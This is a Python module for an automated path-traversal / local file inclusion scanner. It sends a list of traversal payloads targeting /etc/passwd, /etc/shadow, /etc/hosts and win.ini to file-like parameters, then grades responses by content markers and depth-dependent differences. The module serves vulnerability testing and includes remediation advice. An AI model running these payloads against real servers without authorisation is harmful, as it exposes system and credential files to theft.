"""LFI / path-traversal engine.

Candidate parameters are tested with a controlled set of traversal payloads.
Evidence requirements:
  - a known content marker (e.g. /etc/passwd "root:x:0:0", Windows win.ini
    "[fonts]") present in the response body -> verified.
  - consistent status/length divergence with depth (../../.. vs ../../../..) ->
    needs_review (possible but not proven file inclusion).
Everything else is a false positive.
"""
from __future__ import annotations

import re

from hunting.engines.base import BaseEngine, Verdict, VERIFIED, FALSE_POSITIVE, \
    NEEDS_REVIEW, SKIPPED

_LFI_PARAMS = ("file", "path", "filename", "download", "template", "include",
               "page", "doc", "document", "name", "lang", "dir", "folder")

# (label, payload, marker regex)
_PAYLOADS = [
    ("etc_passwd", "../../../../etc/passwd", re.compile(r"root:.*:0:0:")),
    ("etc_passwd_enc", "..%2f..%2f..%2f..%2fetc%2fpasswd", re.compile(r"root:.*:0:0:")),
    ("etc_passwd_dotdot", "....//....//....//....//etc/passwd", re.compile(r"root:.*:0:0:")),
    ("etc_passwd_abs", "/etc/passwd", re.compile(r"root:.*:0:0:")),
    ("win_ini", "..\\..\\..\\..\\windows\\win.ini", re.compile(r"\[fonts\]", re.I)),
    ("win_ini_abs", r"C:\windows\win.ini", re.compile(r"\[fonts\]", re.I)),
    ("etc_hosts", "../../../../etc/hosts", re.compile(r"localhost", re.I)),
    ("etc_shadow", "../../../../etc/shadow", re.compile(r"root:.*:")),
]

_DEPTH_PATTERNS = ("/etc/passwd", "win.ini", "/etc/hosts", "/etc/shadow")


class LFIEngine(BaseEngine):
    name = "lfi"
    severity = "high"

    def run(self, candidate) -> Verdict:
        url = self.target_url(candidate)
        param = candidate["parameter"]
        if not param:
            return Verdict(FALSE_POSITIVE, 0.0, ["no parameter"])
        if param.lower() not in _LFI_PARAMS:
            return Verdict(SKIPPED, 0.0, [f"param {param!r} not a file/path surface"])

        baseline = self.send("GET", url, params={param: "x"}, candidate=candidate,
                             payload="x", category="baseline", baseline=True)
        if baseline.error or baseline.status_code == 0:
            return Verdict(SKIPPED, 0.0, ["baseline failed"])

        for label, payload, marker in _PAYLOADS:
            resp = self.send("GET", url, params={param: payload}, candidate=candidate,
                             payload=payload, category="lfi_traversal")
            if resp.error or resp.status_code == 0:
                continue
            if marker.search(resp.body):
                verdict = Verdict(
                    VERIFIED, 0.92,
                    [f"traversal payload {label!r} returned file contents "
                     f"(marker present)"],
                    severity="high",
                    title="Local File Inclusion / Path Traversal",
                    description=(f"Parameter {param!r} accepts traversal payloads and "
                                 f"returned {label.replace('_', ' ')} content."),
                    impact="Arbitrary file read on the server (source code, config, "
                           "credentials).",
                    remediation="Validate and canonicalize paths; deny traversal "
                                "sequences; use an allowlist of safe files.",
                    references=["https://owasp.org/www-community/attacks/Path_Traversal"])
                verdict.evidence_id = self._evidence(candidate)
                return verdict

        # differential: growing traversal depth changes response => suspicious
        depth_anomaly = self._depth_anomaly(candidate, url, param, baseline)
        if depth_anomaly:
            return Verdict(NEEDS_REVIEW, 0.4, depth_anomaly)
        return Verdict(FALSE_POSITIVE, 0.15,
                       ["no file-content markers and no depth-dependent behavior"])

    def _depth_anomaly(self, candidate, url, param, baseline) -> list[str]:
        sigs = {}
        for depth in (1, 3, 6):
            payload = "../" * depth + "etc/passwd"
            resp = self.send("GET", url, params={param: payload}, candidate=candidate,
                             payload=payload, category="lfi_depth")
            if resp.error or resp.status_code == 0:
                continue
            sigs[depth] = (resp.status_code, resp.body_bytes)
        if len(sigs) < 2:
            return []
        vals = sorted(sigs.items())
        codes = {c for _, (c, _l) in vals}
        if len(codes) > 1:
            return [f"response code varies with traversal depth: {sigs}"]
        lens = [l for _, (_c, l) in vals]
        if max(lens) - min(lens) > 400:
            return [f"response length varies with traversal depth: {sigs}"]
        return []